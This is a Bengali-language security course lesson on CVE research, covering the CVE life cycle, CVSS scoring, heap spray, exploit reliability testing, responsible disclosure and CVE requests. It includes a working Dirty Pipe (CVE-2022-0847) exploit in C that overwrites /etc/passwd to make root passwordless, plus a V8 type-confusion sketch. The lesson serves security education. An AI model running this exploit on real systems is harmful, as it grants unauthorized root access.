# ক্লাস ২৭: CVE Research ও Full Exploit Development 🏆

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** Fuzzing, Assembly, Debugging tools

---

## 🎯 এই ক্লাসে যা শিখবেন

- CVE discovery প্রক্রিয়া (full end-to-end)
- Real CVE analysis (stack-based, heap, logic)
- CVSS scoring
- Responsible disclosure
- Exploit reliability ও hardening bypass
- PoC → weaponized exploit

---

## ১. CVE Life Cycle

```
Discovery → Analysis → Reporting → Patch → Disclosure

1. আপনি vulnerability খুঁজে পেলেন (fuzzing, code review, RE)
2. PoC তৈরি করুন (crash reproduce করুন)
3. Exploitability confirm করুন
4. CVSS score calculate করুন
5. Vendor কে report করুন (Security Response Team)
6. CVE ID request করুন (cve.org, or MITRE)
7. Vendor → patch release
8. Full disclosure (60-90 days সাধারণত)

CVSS v3.1 Score Components:
├── Attack Vector: Network/Adjacent/Local/Physical
├── Attack Complexity: Low/High
├── Privileges Required: None/Low/High
├── User Interaction: None/Required
├── Scope: Unchanged/Changed
├── Confidentiality Impact: None/Low/High
├── Integrity Impact: None/Low/High
└── Availability Impact: None/Low/High

Score 9.0-10.0 = Critical
Score 7.0-8.9  = High
Score 4.0-6.9  = Medium
Score 0.1-3.9  = Low
```

---

## ২. Real CVE Analysis — CVE-2022-0847 (Dirty Pipe)

```c
// CVE-2022-0847 — Linux Kernel Dirty Pipe
// Severity: 7.8 (HIGH) — LPE
// Discoverer: Max Kellermann
// Version: Linux 5.8+

// Vulnerability: pipe_write() এ flags ঠিকমতো initialize হয় না
// Impact: read-only file এ write করতে পারবেন (including /etc/shadow, /bin/sudo!)

// Exploit (simplified):
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>

static void prepare_pipe(int p[2]) {
    if (pipe(p)) abort();
    const unsigned pipe_size = fcntl(p[1], F_GETPIPE_SZ);
    static char buffer[65536];

    // Pipe buffer ভরে দিন (flags uninitialized):
    for (unsigned r = pipe_size; r > 0;) {
        unsigned n = r > sizeof(buffer) ? sizeof(buffer) : r;
        write(p[1], buffer, n);
        r -= n;
    }

    // Empty করুন (flags এখনো আছে — bug!):
    for (unsigned r = pipe_size; r > 0;) {
        unsigned n = r > sizeof(buffer) ? sizeof(buffer) : r;
        read(p[0], buffer, n);
        r -= n;
    }
}

int main(int argc, char **argv) {
    // Target: /etc/passwd কে write করা (পড়ার permission শুধু)
    const char *const path = "/etc/passwd";
    const char *const data = "root::0:0:root:/root:/bin/bash\n";

    int fd = open(path, O_RDONLY);
    if (fd < 0) { perror("open"); return -1; }

    int p[2];
    prepare_pipe(p);

    // Read 1 byte (cursor move):
    off_t offset = 0;
    ssize_t nbytes = splice(fd, &offset, p[1], NULL, 1, 0);

    // এখন write করুন — TOCTOU race: flags বলছে "mergeable" কিন্তু read-only!
    nbytes = write(p[1], data, strlen(data));

    // splice back:
    splice(p[0], NULL, fd, &offset, nbytes, 0);

    fprintf(stderr, "[+] /etc/passwd patched! Try: su root (no password)\n");
    return 0;
}

// Patch: pipe_write() এ PIPE_BUF_FLAG_CAN_MERGE clear করুন
// commit: 9d2231c5d74e13b2a0546fee6737ee4446017903
```

---

## ৩. CVE-2021-21166 — Chrome Type Confusion

```javascript
// CVE-2021-21166 — V8 Type Confusion
// CVSS: 8.8 (HIGH) — RCE
// Discoverer: Alison Huffman (Microsoft Browser Vulnerability Research)

// Root Cause: Concurrent code execution এ type assumption
// Impact: Remote Code Execution via crafted HTML

// Simplified demonstration (educational):
// Production exploit: far more complex JIT manipulation

// Type Confusion concept:
class Arr {
  constructor() {
    this.items = new Array(10);
  }
  getItem(i) {
    return this.items[i];
  }
}

// JIT optimization: getItem always gets integer i
// Attack: change items type → JIT doesn't check → OOB access

// V8 Exploit Primitives:
// addrof: get address of arbitrary object
// fakeobj: create object at arbitrary address
// These together → arbitrary read/write → shell!
```

---

## ৪. Exploit Reliability Engineering

```python
#!/usr/bin/env python3
# reliable_exploit.py — production-quality exploit considerations

# ─── Heap Spray (improve reliability) ─────────────────────
# Many exploits need objects at predictable addresses
# Heap spray: controlled allocations fill memory

def heap_spray(target_addr, payload):
    """Fill heap with payload at predictable location"""
    spray_size = 0x1000000  # 16MB spray
    chunk_size = 0x1000

    # Each chunk: NOP sled + shellcode (payload at end)
    nop_sled = b"\x90" * (chunk_size - len(payload))
    chunk = nop_sled + payload

    # Allocate many chunks → predictable target_addr!
    chunks = [chunk] * (spray_size // chunk_size)
    return chunks

# ─── ASLR Bypass: Info Leak ───────────────────────────────
# Step 1: Memory leak খুঁজুন (format string, OOB read)
# Step 2: Leaked address → calculate base
# Step 3: Real exploit with known base

# Common leak patterns:
# Format string: printf("%p %p %p") → stack leak!
# OOB read: array[max+1] → heap metadata leak
# Use-after-free: freed pointer dereference → old allocation

# ─── Exploit Verification ─────────────────────────────────
def verify_exploit(target, iterations=100):
    """Exploit reliability test"""
    success = 0
    for i in range(iterations):
        try:
            result = run_exploit(target)
            if "uid=0" in result or "root" in result:
                success += 1
        except: pass

    reliability = (success / iterations) * 100
    print(f"[*] Reliability: {reliability:.1f}% ({success}/{iterations})")
    return reliability

# Production threshold: > 85% reliability
```

---

## ৫. Responsible Disclosure Template

````markdown
# Security Vulnerability Report

**Vendor:** Company Name
**Product:** Software Name v1.0.0
**Reporter:** Your Name / Handle
**Date:** 2024-01-01

## Summary

Stack-based buffer overflow in the `parse_request()` function allowing
remote code execution without authentication.

## CVSS Score

**Score:** 9.8 (Critical)

- Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

## Affected Versions

- v1.0.0 through v2.3.1

## Proof of Concept

```python
from pwn import *
# PoC code here
payload = b"A" * 128 + p64(0x41414141)
...
```
````

## Steps to Reproduce

1. Server start করুন: `./server -p 8080`
2. PoC চালান: `python3 poc.py target.com 8080`
3. Result: crash with RIP = 0x4141414141414141

## Impact

- Attacker can execute arbitrary code as server process user
- No authentication required
- Network accessible

## Remediation

- Bounds checking in `parse_request()` line 142
- Use `strnlen()` instead of `strlen()`
- Enable Stack Protector (`-fstack-protector-all`)

## Timeline

- 2024-01-01: Discovery
- 2024-01-02: Initial vendor contact (security@vendor.com)
- 2024-01-03: Vendor acknowledged
- 2024-03-01: Patch released
- 2024-03-15: Full disclosure (90 days)

````

---

## ৬. CVE Submission Process

```bash
# ─── CVE Request ─────────────────────────────────────────
# 1. cve.org/CVERe questerRole → account তৈরি করুন
# 2. "Request a CVE ID" form fill করুন
# 3. অথবা: MITRE directly: cve-assign@mitre.org

# Email template:
Subject: [CVE Request] Stack Overflow in Product X

Requesting a CVE ID for a stack-based buffer overflow
in Product X v1.0.0 discovered on January 1, 2024.

Product: X
Version: 1.0.0
Type: CWE-121 (Stack-based Buffer Overflow)
Researcher: Your Name

# ─── NVD (National Vulnerability Database) ────────────────
# CVE ID পেলে → NVD তে entry হবে
# CVSS vector অন্যরা calculate করতে পারে
# Public disclosure এর পর searchable!

# ─── Vendor Contact Tips ─────────────────────────────────
# Email: security@vendor.com, psirt@vendor.com
# HackerOne/Bugcrowd platform (যদি থাকে)
# PGP encrypt করুন (key: keybase.io/vendor)
# Subject: [SECURITY] Product vuln report

# ─── Bug Bounty Alternative ──────────────────────────────
# অনেক vendor → bug bounty program আছে ($$$)
# HackerOne, Bugcrowd, Intigriti
````

---

## ✅ চেকলিস্ট

- [ ] একটি CVE analysis সম্পূর্ণ পড়েছি (Mandiant blog)
- [ ] CVSS score calculate করতে পারি
- [ ] Dirty Pipe exploit বুঝি
- [ ] Responsible disclosure template লিখেছি
- [ ] CVE ID request process জানি
- [ ] Heap spray concept বুঁঝি
- [ ] Exploit reliability testing করেছি
- [ ] cve.org তে account তৈরি করেছি

---

[⬅️ Class 26: Fuzzing](class-26.md) | [🏠 হোম](README.md) | [➡️ Class 28: Bug Bounty Mastery](class-28.md)
